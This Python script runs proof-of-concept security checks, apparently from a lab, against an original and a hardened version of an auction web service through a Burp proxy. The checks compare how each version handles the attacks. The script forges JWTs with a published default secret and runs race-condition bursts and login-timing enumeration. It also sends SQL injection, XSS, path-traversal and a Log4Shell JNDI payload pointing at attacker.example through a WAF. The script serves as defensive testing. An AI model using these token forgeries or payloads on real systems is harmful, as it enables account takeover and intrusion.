"""Runs every PoC of IMPROVEMENT_REPORT against the original (base) and Phase 2 through an HTTP proxy
(Burp), so each request/response can be captured. Every request carries `X-PoC: <id>-<target>`.

usage: python3 -I poc_burp.py [proxy=http://192.168.144.1:8080] [base=http://localhost:8889] [p2=http://localhost:8888]
       [waf=http://localhost:8001] [gateway=http://localhost:8000]
Local/lab stacks only.

Race PoCs (C2, C4, V28, Dutch) are timing sensitive: the proxy serializes and delays requests, so the
counts through Burp understate the original's races. Use them to capture example requests; the
authoritative counts come from bench/functional/suite.py run without a proxy.
"""
import base64, hashlib, hmac, json, random, string, sys, threading, time, collections
import urllib.error, urllib.request
from datetime import datetime, timedelta, timezone

PROXY = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.144.1:8080"
TARGETS = {"base": sys.argv[2] if len(sys.argv) > 2 else "http://localhost:8889",
           "p2": sys.argv[3] if len(sys.argv) > 3 else "http://localhost:8888"}
WAF = sys.argv[4] if len(sys.argv) > 4 else "http://localhost:8001"
GW = sys.argv[5] if len(sys.argv) > 5 else "http://localhost:8000"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({"http": PROXY, "https": PROXY}))
DEFAULT_SECRET = b"kronyka-default-super-secret-hmac-sha256-key-32-chars-minimum!"
LOG = []


def req(base, method, path, body=None, token=None, headers=None, raw=None, tag="-"):
    h = {"Content-Type": "application/json", "X-PoC": tag}
    if token:
        h["Authorization"] = f"Bearer {token}"
    h.update(headers or {})
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    r = urllib.request.Request(base + path, data=data, method=method, headers=h)
    t0 = time.perf_counter()
    try:
        with OPENER.open(r, timeout=60) as resp:
            out = resp.status, resp.read().decode(errors="replace"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        out = e.code, e.read().decode(errors="replace"), dict(e.headers)
    except Exception as e:  # noqa: BLE001
        out = -1, repr(e), {}
    status = out[0]
    if out[1].lstrip().startswith("<html><head><title>Burp Suite"):
        status = "BURP_ERR"   # Burp's own error page (e.g. too many parallel connections), not the app
    return status, out[1], out[2], (time.perf_counter() - t0) * 1000


def res(body):
    try:
        return json.loads(body).get("result") or {}
    except Exception:  # noqa: BLE001
        return {}


def show(poc, target, what, r, n=150):
    line = f"[{poc:<4} {target:<4}] {what:<52} -> {r[0]} {r[1][:n].replace(chr(10), ' ')}"
    print(line)
    LOG.append(line)


def rnd(k=8):
    return "".join(random.choices(string.ascii_lowercase, k=k))


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def user(base, tag, prefix="poc"):
    name = prefix + rnd()
    req(base, "POST", "/api/auth/register", {"username": name, "password": "Passw0rd!", "full_name": name}, tag=tag)
    tok = res(req(base, "POST", "/api/auth/login", {"username": name, "password": "Passw0rd!"}, tag=tag)[1])["access_token"]
    uid = res(req(base, "GET", "/api/auth/me", token=tok, tag=tag)[1])["user_id"]
    return name, tok, uid


def b64(x):
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()


def sha(bid, salt):
    return hashlib.sha256(f"{bid}_{salt}".encode()).hexdigest()


def vickrey(base, tok, tag, commit_s=300, reveal_s=600):
    n = datetime.now(timezone.utc)
    return res(req(base, "POST", "/api/auctions", {"title": "PoC Vickrey", "reserve_price": 100, "start_time": iso(n),
              "commit_end_time": iso(n + timedelta(seconds=commit_s)), "reveal_end_time": iso(n + timedelta(seconds=reveal_s))},
              token=tok, tag=tag)[1]).get("auction_id")


def burst(fns):
    bar = threading.Barrier(len(fns)); out = [None] * len(fns)
    def run(i, f): bar.wait(); out[i] = f()
    ts = [threading.Thread(target=run, args=(i, f)) for i, f in enumerate(fns)]
    [t.start() for t in ts]; [t.join() for t in ts]
    return out


SALT = "poc-salt-0123456789"
for target, B in TARGETS.items():
    print(f"\n================ {target.upper()}  {B}")
    t = lambda poc: f"{poc}-{target}"
    alice, ta, ida = user(B, t("SETUP"), "alice")
    bob, tb, idb = user(B, t("SETUP"), "bob")

    # V1 forged token with the published default secret
    claims = {"sub": idb, "username": bob, "iat": int(time.time()), "exp": 9999999999}
    h, p = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode()), b64(json.dumps(claims).encode())
    forged = f"{h}.{p}." + b64(hmac.new(DEFAULT_SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    show("V1", target, "token signed with the default secret -> /me", req(B, "GET", "/api/auth/me", token=forged, tag=t("V1")))

    # V0 order: garbage header must be rejected before decoding (behavioural check only)
    show("V0", target, "malformed base64 header", req(B, "GET", "/api/auth/me", token="A" * 64 + "=.e30.x", tag=t("V0")))

    # V6 token of a user that does not exist
    ghost = {"sub": "00000000-0000-7000-8000-000000000000", "exp": 9999999999}
    p2 = b64(json.dumps(ghost).encode())
    gtok = forged if target == "p2" else f"{h}.{p2}." + b64(hmac.new(DEFAULT_SECRET, f"{h}.{p2}".encode(), hashlib.sha256).digest())
    show("V6", target, "create auction with token of missing user", req(B, "POST", "/api/auctions", {"title": "x", "reserve_price": 1,
         "start_time": iso(datetime.now(timezone.utc)), "commit_end_time": iso(datetime.now(timezone.utc) + timedelta(minutes=5)),
         "reveal_end_time": iso(datetime.now(timezone.utc) + timedelta(minutes=9))}, token=gtok, tag=t("V6")))

    # V2 seller commits on own auction
    v = vickrey(B, ta, t("V2"))
    show("V2", target, "seller commits on own Vickrey", req(B, "POST", f"/api/auctions/{v}/commit",
         {"blind_hash": sha(150, SALT), "lockup_deposit": 150}, token=ta, tag=t("V2")))

    # V5 timing
    tn = sorted(req(B, "POST", "/api/auth/login", {"username": "nobody" + rnd(), "password": "Passw0rd!"}, tag=t("V5"))[3] for _ in range(5))[2]
    te = sorted(req(B, "POST", "/api/auth/login", {"username": alice, "password": "wrongpw"}, tag=t("V5"))[3] for _ in range(5))[2]
    line = f"[V5   {target:<4}] login time unknown user vs wrong password          -> {tn:.0f} ms vs {te:.0f} ms"
    print(line); LOG.append(line)

    # V8 big body, V13 deep page, V18 case, V19 lenient JSON, V20 echo, V21 content type, V26 404
    show("V8", target, "login with 2 MB body", req(B, "POST", "/api/auth/login",
         raw=b'{"username":"' + b"a" * 2_000_000 + b'","password":"x"}', tag=t("V8")))
    show("V13", target, "list page=99999999", req(B, "GET", "/api/auctions?page=99999999&size=100", tag=t("V13")))
    show("V18", target, "register ALICE when alice exists", req(B, "POST", "/api/auth/register",
         {"username": alice.upper(), "password": "Passw0rd!", "full_name": "x"}, tag=t("V18")))
    show("V19", target, "login with non-standard JSON (unquoted)", req(B, "POST", "/api/auth/login",
         raw=f"{{username: {alice}, password: Passw0rd!}}".encode(), tag=t("V19")))
    show("V20", target, "malformed JSON echoes input?", req(B, "POST", "/api/auth/login", raw=b'{"username": "<script>alert(1)', tag=t("V20")))
    show("V21", target, "Content-Type text/plain", req(B, "POST", "/api/auth/login", raw=b"x",
         headers={"Content-Type": "text/plain"}, tag=t("V21")))
    show("V26", target, "unknown path with token", req(B, "GET", "/api/does-not-exist", token=ta, tag=t("V26")))
    show("V25", target, "/actuator/health as normal user", req(B, "GET", "/actuator/health", token=ta, tag=t("V25")))
    show("V16", target, "/v3/api-docs public", req(B, "GET", "/v3/api-docs", tag=t("V16")), 60)
    n = datetime.now(timezone.utc)
    show("V27", target, "Dutch with floor_price = 0", req(B, "POST", "/api/auctions/dutch", {"title": "d", "start_price": 100,
         "floor_price": 0, "step_decrement": 1, "step_interval_seconds": 60, "start_time": iso(n - timedelta(seconds=1)),
         "end_time": iso(n + timedelta(hours=1))}, token=ta, tag=t("V27")))
    show("V29", target, "login with an invalid token attached", req(B, "POST", "/api/auth/login",
         {"username": alice, "password": "Passw0rd!"}, headers={"Authorization": "Bearer bad.token.x"}, tag=t("V29")))

    # C4 concurrent duplicate registration
    name = "dup" + rnd()
    out = burst([lambda: req(B, "POST", "/api/auth/register", {"username": name, "password": "Passw0rd!", "full_name": "d"}, tag=t("C4"))] * 20)
    line = f"[C4   {target:<4}] 20 concurrent registrations, same name             -> {dict(collections.Counter(o[0] for o in out))}"
    print(line); LOG.append(line)

    # V28 same bidder commits 10x concurrently
    v = vickrey(B, ta, t("V28"))
    out = burst([lambda i=i: req(B, "POST", f"/api/auctions/{v}/commit", {"blind_hash": sha(500 + i, SALT), "lockup_deposit": 600},
                 token=tb, tag=t("V28")) for i in range(10)])
    ids = {res(o[1]).get("bid_id") for o in out if o[0] == 201}
    line = f"[V28  {target:<4}] 1 bidder commits 10x concurrently                  -> {len(ids)} distinct bid_id"
    print(line); LOG.append(line)

    # C2 cancel || commit
    buyers = [user(B, t("C2"), "buy") for _ in range(5)]
    lost = 0
    for i in range(10):
        v = vickrey(B, ta, t("C2"))
        o = burst([lambda v=v: req(B, "DELETE", f"/api/auctions/{v}", token=ta, tag=t("C2"))] +
                  [lambda v=v, u=u: req(B, "POST", f"/api/auctions/{v}/commit", {"blind_hash": sha(500, SALT), "lockup_deposit": 500},
                                        token=u[1], tag=t("C2")) for u in buyers])
        lost += o[0][0] == 200 and any(x[0] == 201 for x in o[1:])
    line = f"[C2   {target:<4}] cancel || 5 commits (10 trials)                     -> {lost}/10 cancelled auctions kept bids"
    print(line); LOG.append(line)

    # Dutch: 30 concurrent buyers
    n = datetime.now(timezone.utc)
    d = res(req(B, "POST", "/api/auctions/dutch", {"title": "flash", "start_price": 1000, "floor_price": 10, "step_decrement": 1,
            "step_interval_seconds": 60, "start_time": iso(n - timedelta(seconds=1)), "end_time": iso(n + timedelta(hours=1))},
            token=ta, tag=t("DUTCH"))[1]).get("auction_id")
    many = [user(B, t("DUTCH"), "fb") for _ in range(20)]
    out = burst([lambda u=u: req(B, "POST", f"/api/auctions/{d}/buy-dutch", token=u[1], tag=t("DUTCH")) for u in many])
    line = f"[DUT  {target:<4}] 20 concurrent buyers                               -> {dict(collections.Counter(o[0] for o in out))}"
    print(line); LOG.append(line)

    # price caching headers
    r = req(B, "GET", f"/api/auctions/{d}/price", tag=t("PRICE"))
    line = f"[PRC  {target:<4}] /price headers                                    -> Cache-Control={r[2].get('Cache-Control')} ETag={r[2].get('ETag')}"
    print(line); LOG.append(line)

print("\n================ P2 ONLY: gateway / WAF")
_, tg, _ = user(TARGETS["p2"], "SETUP-p2", "gw")
for i in range(5):
    r = req(GW, "POST", "/api/auctions/00000000-0000-7000-8000-000000000000/buy-dutch", token=tg, tag="RATE-p2")
show("RATE", "p2", "5x buy-dutch through gateway (limit 2 r/s)", r)
show("413", "p2", "20 KB body through gateway", req(GW, "POST", "/api/auth/login", raw=b'{"username":"' + b"a" * 20000 + b'"}', tag="BODY-p2"))
attacks = [("SQLI", "GET", "/api/auctions?type=VICKREY'%20OR%20'1'='1", None, {}),
           ("XSS", "POST", "/api/auth/register", {"username": "x" + rnd(), "password": "Passw0rd!", "full_name": "<script>alert(1)</script>"}, {}),
           ("JNDI", "GET", "/api/auctions", None, {"User-Agent": "${jndi:ldap://attacker.example/a}"}),
           ("TRAV", "GET", "/api/auctions?file=../../../../etc/passwd", None, {}),
           ("SCAN", "GET", "/api/auctions", None, {"User-Agent": "sqlmap/1.7"})]
for name, m, p, b, hd in attacks:
    show("WAF", "p2", f"{name} through WAF", req(WAF, m, p, b, headers=hd, tag=f"WAF-{name}-p2"), 80)
show("WAF", "p2", "benign list through WAF", req(WAF, "GET", "/api/auctions?page=0&size=5", tag="WAF-OK-p2"), 60)

open("poc_burp_result.txt", "w").write("\n".join(LOG) + "\n")
print("\nwritten poc_burp_result.txt")
